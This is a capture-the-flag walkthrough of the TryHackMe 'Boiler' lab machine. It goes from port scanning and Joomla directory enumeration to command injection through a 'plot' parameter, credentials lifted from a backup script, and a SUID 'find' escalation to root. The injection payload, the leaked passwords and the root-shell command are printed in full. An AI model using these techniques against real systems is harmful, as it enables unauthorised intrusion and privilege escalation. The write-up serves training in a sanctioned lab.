# Boiler — TryHackMe Writeup

A walkthrough of **Boiler**, a medium-difficulty Linux machine on TryHackMe. The box chains anonymous FTP reconnaissance with a ROT13-encoded hint, directory enumeration against a Joomla installation, an exposed test endpoint vulnerable to command injection, credential reuse between two local accounts, and a GTFOBins-based `find` sudo escalation to root.

---

## Table of Contents

- [Machine Information](#machine-information)
- [Reconnaissance](#reconnaissance)
  - [Full Port Scan](#full-port-scan)
  - [Service and Version Detection](#service-and-version-detection)
- [Enumeration](#enumeration)
  - [Anonymous FTP Access](#anonymous-ftp-access)
  - [Webmin on Port 10000](#webmin-on-port-10000)
  - [Directory Enumeration on Port 80](#directory-enumeration-on-port-80)
  - [Joomla Test Directory](#joomla-test-directory)
- [Initial Foothold](#initial-foothold)
  - [Command Injection via plot Parameter](#command-injection-via-plot-parameter)
  - [Gaining a Stable Shell](#gaining-a-stable-shell)
  - [Credential Reuse to a Second User](#credential-reuse-to-a-second-user)
- [Privilege Escalation](#privilege-escalation)
  - [Sudo Enumeration](#sudo-enumeration)
  - [SUID Binary Enumeration](#suid-binary-enumeration)
  - [GTFOBins Escalation via find](#gtfobins-escalation-via-find)
- [Summary](#summary)

---

## Machine Information

| Property | Value |
|---|---|
| Platform | TryHackMe |
| Difficulty | Medium |
| OS | Linux |
| Target IP | `10.49.186.225` |
| Hostname | `Vulnerable` |

---

## Reconnaissance

### Full Port Scan

An initial all-port Nmap scan was run against the target to identify open services.

```text
Nmap scan report for ip-10-49-186-225.ap-south-1.compute.internal (10.49.186.225)
Host is up, received reset ttl 64 (0.00030s latency).
Scanned at 2026-12-02 03:18:38 UTC for 2s
Not shown: 65531 closed tcp ports (reset)
PORT      STATE SERVICE          REASON
21/tcp    open  ftp              syn-ack ttl 64
80/tcp    open  http             syn-ack ttl 64
10000/tcp open  snet-sensor-mgmt syn-ack ttl 64
55007/tcp open  unknown          syn-ack ttl 64
```

### Service and Version Detection

A follow-up scan with service and version detection was run to fingerprint each open port.

```text
PORT      STATE SERVICE REASON         VERSION
21/tcp    open  ftp     syn-ack ttl 64 vsftpd 3.0.3
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:10.49.94.241
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp    open  http    syn-ack ttl 64 Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Apache2 Ubuntu Default Page: It works
| http-robots.txt: 1 disallowed entry
|_/
10000/tcp open  http    syn-ack ttl 64 MiniServ 1.930 (Webmin httpd)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).
|_http-favicon: Unknown favicon MD5: F4BC7F6121125C65C71503897F1E0C12
55007/tcp open  ssh     syn-ack ttl 64 OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 e3:ab:e1:39:2d:95:eb:13:55:16:d6:ce:8d:f9:11:e5 (RSA)
|   256 ae:de:f2:bb:b7:8a:00:70:20:74:56:76:25:c0:df:38 (ECDSA)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPsAMyp7Cf1qf50P6K9P2n30r4MVz09NnjX7LvcKgG2p
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

Key findings:

- **FTP** — `vsftpd 3.0.3` with **anonymous login allowed**.
- **HTTP (80)** — Apache 2.4.18 on Ubuntu, serving the default Apache page with a `robots.txt` disallowing the root path.
- **Webmin (10000)** — `MiniServ 1.930`, a server administration panel.
- **SSH** — running on the non-standard port `55007`, `OpenSSH 7.2p2`.

---

## Enumeration

### Anonymous FTP Access

Anonymous FTP login was available and used to list the available files.

```bash
ftp> ls -lah
```

```text
229 Entering Extended Passive Mode (|||40092|)
150 Here comes the directory listing.
drwxr-xr-x    2 ftp      ftp          4096 Aug 22  2019 .
drwxr-xr-x    2 ftp      ftp          4096 Aug 22  2019 ..
-rw-r--r--    1 ftp      ftp            74 Aug 21  2019 .info.txt
226 Directory send OK.
```

A hidden file, `.info.txt`, contained an obfuscated message:

```bash
cat .info.txt
```

```text
Whfg jnagrq gb frr vs lbh svaq vg. Yby. Erzrzore: Rahzrengvba vf gur xrl!
```

This was identified as ROT13-encoded text. Decoding it revealed:

```text
Just wanted to see if you find it. Lol. Remember: Enumeration is the key!
```

This served as a hint that thorough enumeration of other services would be necessary.

### Webmin on Port 10000

Following the hint, the Webmin service on port 10000 was checked first, over HTTPS:

```
https://10.49.186.225:10000/
```

A Webmin CMS login panel was found at this port, but no directly exploitable vector was identified here, and further enumeration of the panel itself was not fruitful.

### Directory Enumeration on Port 80

Attention shifted to port 80, which had served only the default Apache page. Burp Suite was used alongside directory brute-forcing with `gobuster`.

```text
Starting gobuster in directory enumeration mode
===============================================================
/.htpasswd            (Status: 403) [Size: 297]
/.htaccess            (Status: 403) [Size: 297]
/joomla               (Status: 301) [Size: 315] [--> http://10.49.186.225/joomla/]
```

This revealed a hidden Joomla installation at `/joomla`.

### Joomla Test Directory

Further directory brute-forcing within the Joomla path revealed several additional directories:

```text
/_archive             (Status: 301) [Size: 324] [--> http://10.49.186.225/joomla/_archive/]
/_database            (Status: 301) [Size: 325] [--> http://10.49.186.225/joomla/_database/]
/_files               (Status: 301) [Size: 322] [--> http://10.49.186.225/joomla/_files/]
/_test                (Status: 301) [Size: 321] [--> http://10.49.186.225/joomla/_test/]
```

The `_test` directory proved to be the most interesting, containing an archive file, `sar2ascii.tar`. Extracting and reviewing its contents revealed an internal log file that pointed to a vulnerable endpoint: a `plot` parameter susceptible to command injection.

---

## Initial Foothold

### Command Injection via plot Parameter

The identified endpoint was tested directly for command injection by chaining an additional command onto the `plot` parameter:

```
http://10.49.186.225/joomla/_test/index.php?plot=;cat%20log.txt
```

The injected command executed successfully, and the resulting log output — displayed in the application's panel — disclosed a valid SSH username and password pair:

```text
basterd :: superduperp@$$
```

### Gaining a Stable Shell

The command injection vector was used to confirm local code execution and identity:

```bash
$ id
```

```text
uid=1001(basterd) gid=1001(basterd) groups=1001(basterd)
```

A more usable shell was then spawned:

```bash
$ /bin/bash
```

```text
basterd@Vulnerable:~$
```

### Credential Reuse to a Second User

With a shell as `basterd`, a backup script in the home directory was reviewed and found to contain a second set of credentials, embedded as a code comment.

```bash
cat backup.sh
```

```bash
REMOTE=1.2.3.4

SOURCE=/home/stoner
TARGET=/usr/local/backup

LOG=/home/stoner/bck.log

DATE=`date +%y\.%m\.%d\.`

USER=stoner
#superduperp@$$no1knows
```

This disclosed credentials for the `stoner` user, which were used to switch to that account.

```bash
stoner@Vulnerable:~$ ls -lah
```

```text
total 20K
drwxr-x--- 4 stoner stoner 4.0K Dec  2 05:57 .
drwxr-xr-x 4 root   root   4.0K Aug 22  2019 ..
drwx------ 2 stoner stoner 4.0K Dec  2 05:57 .cache
drwxrwxr-x 2 stoner stoner 4.0K Aug 22  2019 .nano
-rw-r--r-- 1 stoner stoner   34 Aug 21  2019 .secret
```

---

## Privilege Escalation

### Sudo Enumeration

As the `stoner` user, available sudo privileges were enumerated.

```bash
sudo -l
```

```text
User stoner may run the following commands on Vulnerable:
    (root) NOPASSWD: /NotThisTime/MessinWithYa
```

The listed binary did not correspond to a real, usable path, ruling out direct `sudo` abuse through it.

### SUID Binary Enumeration

A search for SUID binaries on the filesystem was performed to identify alternative escalation vectors.

```bash
find / -perm -u=s -type f 2>/dev/null
```

```text
/bin/su
/bin/fusermount
/bin/umount
/bin/mount
/bin/ping6
/bin/ping
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/apache2/suexec-custom
/usr/lib/apache2/suexec-pristine
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/bin/newgidmap
/usr/bin/find
```

The presence of `/usr/bin/find` with the SUID bit set stood out as a well-known, documented GTFOBins escalation vector.

### GTFOBins Escalation via find

The SUID `find` binary was abused using its documented `-exec` escalation technique to spawn a privileged shell.

```bash
find . -exec /bin/sh -p \; -quit
```

```text
# id
uid=1000(stoner) gid=1000(stoner) euid=0(root) groups=1000(stoner),4(adm),24(cdrom),30(dip),46(plugdev),110(lxd),115(lpadmin),116(sambashare)
```

With an effective UID of `0`, the root flag was retrieved directly.

```bash
# cat /root/root.txt
```

```text
It wasn't that hard, was it?
```

---

## Summary

| Stage | Technique |
|---|---|
| Recon | Nmap full port scan and service/version detection |
| Enumeration | Anonymous FTP with a ROT13-encoded hint, directory brute-forcing revealing a hidden Joomla installation |
| Foothold | Command injection via a `plot` parameter, disclosing SSH credentials through log output |
| Credential Access | Plaintext credentials for a second user found in a backup script |
| Privilege Escalation | SUID `find` binary abused via a documented GTFOBins technique |

**Attack chain overview:**

1. Anonymous FTP exposed a ROT13-encoded hint urging thorough enumeration of other services.
2. A Webmin panel on port 10000 was identified but yielded no direct exploitation path.
3. Directory brute-forcing on port 80 uncovered a hidden Joomla installation, and further enumeration within it revealed a `_test` directory containing an archive with an internal log file.
4. That log file pointed to a `plot` parameter vulnerable to command injection, which was exploited to read a log file disclosing valid SSH credentials for the user `basterd`.
5. A backup script in `basterd`'s home directory disclosed a second set of credentials, for the user `stoner`, reused directly to switch accounts.
6. A restrictive, non-functional `sudo` rule for `stoner` ruled out direct sudo abuse, so a search for SUID binaries was performed instead.
7. The SUID `find` binary was abused via its documented GTFOBins `-exec` technique to spawn a root shell and retrieve the final flag.

---

# Jai Shri Ram
